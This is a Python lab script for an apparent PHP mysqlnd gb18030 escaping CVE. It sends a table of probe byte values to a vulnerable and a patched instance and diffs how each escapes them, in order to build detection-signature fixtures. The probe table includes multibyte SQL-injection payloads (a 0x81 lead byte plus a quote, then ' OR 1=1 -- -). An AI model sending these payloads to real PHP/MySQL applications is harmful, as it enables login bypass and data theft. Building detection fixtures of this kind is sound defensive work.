#!/usr/bin/env python3
"""CVE-2026-151070 - send the declared probe values to both arms and record what each engine produced.

Why a script and not a curl session
-----------------------------------
The signature's fixtures have to be derived from measured bytes, not from a payload someone believed:
the vuln arm escapes 0x81 0x27 as ``815c27`` and the patched arm as ``5c815c27`` (php-src af41f33 made
mysqlnd_mbcharlen_gb18030() return 2 for odd lead bytes, so the lead byte now gets its own backslash),
and the *only* honest way to say which values are positives is to ask both arms and diff the answers.
lab/php-150739/poc.py is the model: one table of values, every value sent to every arm, the response
kept per role, and a diff file the store entry is generated from.

What it writes (all under lab/php-151070/probes/)
  probes/vuln.json, probes/patched.json  every request sent to that arm and the full response
  probes/measured.json                   per value: the two X-Lab-Esc answers and whether they differ
  probes/summary.txt                     the same table, for a human reading the session

Nothing here talks to the gateway: this is the "does the exploit work on the victim" half. The
"and it does not work through our control" half is gw-ab.py, which reads the store entry this produces.
"""

import argparse
import datetime
import json
import os
import sys
import urllib.parse
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
OUT_DEFAULT = os.path.join(HERE, "probes")

# The probe table. Every entry is (label, hex of the raw bytes, which routes accept it). The set is
# built around the one thing the CVE is about - a gb18030 lead byte that the vulnerable mysqlnd leaves
# unescaped - and deliberately contains values the two arms agree on, because a fixture set with only
# positives is how a signature ends up matching the world (docs/spec/DETECTION-INPUTS.md section 3).
PROBES = [
    # the reference's own payload: ref/poc/run.sh's default, "\x81' OR 1=1 -- -" style, and the exact
    # byte pair the advisory's phpt asserts (vuln 815c27..., patched 5c815c27...).
    ("gb18030_lead_plus_quote", "8127"),
    ("gb18030_lead_plus_quote_or_1", "8127204f5220313d31202d2d202d"),   # \x81' OR 1=1 -- -
    ("gb18030_lead_plus_quote_comment", "812729204f5220313d3123"),      # \x81') OR 1=#
    ("gb18030_lead_plus_backslash", "815c"),                             # \x81\ : the escape byte itself
    ("gb18030_lead_alone", "81"),                                        # a trailing, unterminated lead byte
    ("gb18030_lead_plus_double_quote", "8122"),                          # \x81"
    ("gb18030_other_odd_leads", "a15cb05cf05c"),                         # more odd leads + backslash
    # A valid 2-byte gb18030 character (lead 0x81, trail 0x30): both arms agree, so it is a negative.
    ("gb18030_valid_two_byte", "8130"),
    ("gb18030_valid_two_byte_word", "c141d04e"),                         # GB2312-era valid pair
    # Values with no multibyte content at all: escaping is identical on both arms (negatives).
    ("plain_quote", "27"),
    ("plain_ascii", "61646d696e"),                                       # "admin"
    ("ascii_sqli_shape", "27204f5220313d312d2d202d"),                    # "' OR 1=1 -- -"
    ("empty", ""),
]

ROUTES = [("mysqli", "/index.php", "username"), ("pdo", "/quote.php", "v")]


def arm_base(role: str, env: dict, override: str) -> str:
    if override:
        return override.rstrip("/")
    port = env["vuln_port"] if role == "vuln" else env["patched_port"]
    return "http://{}:{}".format(env["host"], port)


def read_env() -> dict:
    env = {}
    with open(os.path.join(HERE, ".env")) as handle:
        for line in handle:
            line = line.split("#", 1)[0].strip() if not line.startswith("#") else ""
            if not line or "=" not in line:
                continue
            key, _, value = line.partition("=")
            env[key.strip()] = value.strip().strip("'\"")
    return env


def fetch(url: str, timeout: int = 25):
    request = urllib.request.Request(url, headers={"User-Agent": "ff-poc/151070"})
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            body = response.read().decode("utf-8", "replace")
            headers = {k: v.strip() for k, v in response.getheaders()}
            return {"url": url, "status": response.status, "headers": headers, "body": body}, None
    except Exception as error:                                     # a 500 still carries the headers
        body = getattr(getattr(error, "fp", None), "read", lambda: b"")().decode("utf-8", "replace")
        headers = dict(getattr(error, "headers", None) or {})
        if not headers:
            return None, str(error)
        return {"url": url, "status": getattr(error, "code", None), "headers": headers, "body": body}, None


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--host", default="", help="override the host from .env")
    parser.add_argument("--vuln-url", default="", help="full base URL override for the vuln arm")
    parser.add_argument("--patched-url", default="", help="full base URL override for the patched arm")
    parser.add_argument("--out", default=OUT_DEFAULT)
    parser.add_argument("--only", default="", help="run one probe label")
    args = parser.parse_args(argv)

    env = read_env()
    bases = {"vuln": arm_base("vuln", env, args.vuln_url), "patched": arm_base("patched", env, args.patched_url)}
    os.makedirs(args.out, exist_ok=True)

    results = {role: [] for role in bases}
    measured = []
    for label, hexval in PROBES:
        if args.only and args.only != label:
            continue
        for route, path, param in ROUTES:
            row = {"probe": label, "route": route, "path": path, "param": param, "value_hex": hexval}
            for role, base in bases.items():
                # percent-encode the raw bytes once, the way the fixture spells them (%81%27); a value
                # built by string concatenation instead of quote() is how a `+` silently becomes a space
                # and the arms appear to disagree about the input (lab/php-150739).
                encoded = urllib.parse.quote(bytes.fromhex(hexval), safe="") if hexval else ""
                url = "{}{}?{}={}".format(base, path, param, encoded)
                response, error = fetch(url)
                entry = {"probe": label, "route": route, "url": url, "error": error}
                if response:
                    entry.update({"status": response["status"], "headers": response["headers"],
                                  "body_preview": response["body"][:400]})
                    results[role].append(entry)
                    row[role] = {
                        "status": response["status"],
                        "esc": response["headers"].get("X-Lab-Esc"),
                        "esc_mode": response["headers"].get("X-Lab-Esc-Mode"),
                        "value_hex": response["headers"].get("X-Lab-Value-Hex"),
                        "php": response["headers"].get("X-Lab-PHP"),
                        "client_api": response["headers"].get("X-Lab-Client-Api"),
                        "oracle": response["headers"].get("X-Lab-Oracle"),
                        "login": response["headers"].get("X-Lab-Login"),
                        "login_rows": response["headers"].get("X-Lab-Login-Rows"),
                        "error": response["headers"].get("X-Lab-Error"),
                    }
                else:
                    row[role] = {"error": error}
            vuln_esc = (row["vuln"] or {}).get("esc") if isinstance(row.get("vuln"), dict) else None
            patched_esc = (row["patched"] or {}).get("esc") if isinstance(row.get("patched"), dict) else None
            row["differs"] = (vuln_esc is not None and patched_esc is not None and vuln_esc != patched_esc)
            # The app echoes the value it escaped; if the two arms disagree about the *input*, the
            # transport mangled the payload (e.g. a + that became a space) and the diff above is a lie.
            row["input_agrees"] = (row["vuln"].get("value_hex") == row["patched"].get("value_hex"))
            measured.append(row)

    for role in results:
        with open(os.path.join(args.out, "{}.json".format(role)), "w") as handle:
            json.dump({"arm_facts_file": os.path.join(HERE, "probes", "facts", "{}.json".format(role)),
                       "base": bases[role], "requests": results[role]}, handle, indent=2)
    with open(os.path.join(args.out, "measured.json"), "w") as handle:
        json.dump({"generated": datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
                   "probes": measured}, handle, indent=2)

    lines = ["# CVE-2026-151070 measured escaping - vuln (8.4.26) vs patched (8.4.29)", "#"]
    width = max(len(r["probe"]) for r in measured) + 2
    lines.append("%-*s %-8s %-14s %-14s %s" % (width, "probe/route", "differs", "vuln esc", "patched esc", "input"))
    for r in measured:
        lines.append("%-*s %-8s %-14s %-14s %s" % (
            width, "{} {}".format(r["probe"], r["route"]), "YES" if r["differs"] else "no",
            str((r["vuln"] or {}).get("esc")), str((r["patched"] or {}).get("esc")), r["value_hex"]))
    positive = [r["probe"] for r in measured if r["differs"]]
    lines.append("#")
    lines.append("# {} value/route pairs differ; {} agree".format(len(positive), len(measured) - len(positive)))
    text = "\n".join(lines) + "\n"
    with open(os.path.join(args.out, "summary.txt"), "w") as handle:
        handle.write(text)
    print(text)
    bad = [r for r in measured if r.get("input_agrees") is False]
    if bad:
        print("WARNING: {} probes where the two arms saw different input bytes".format(len(bad)), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
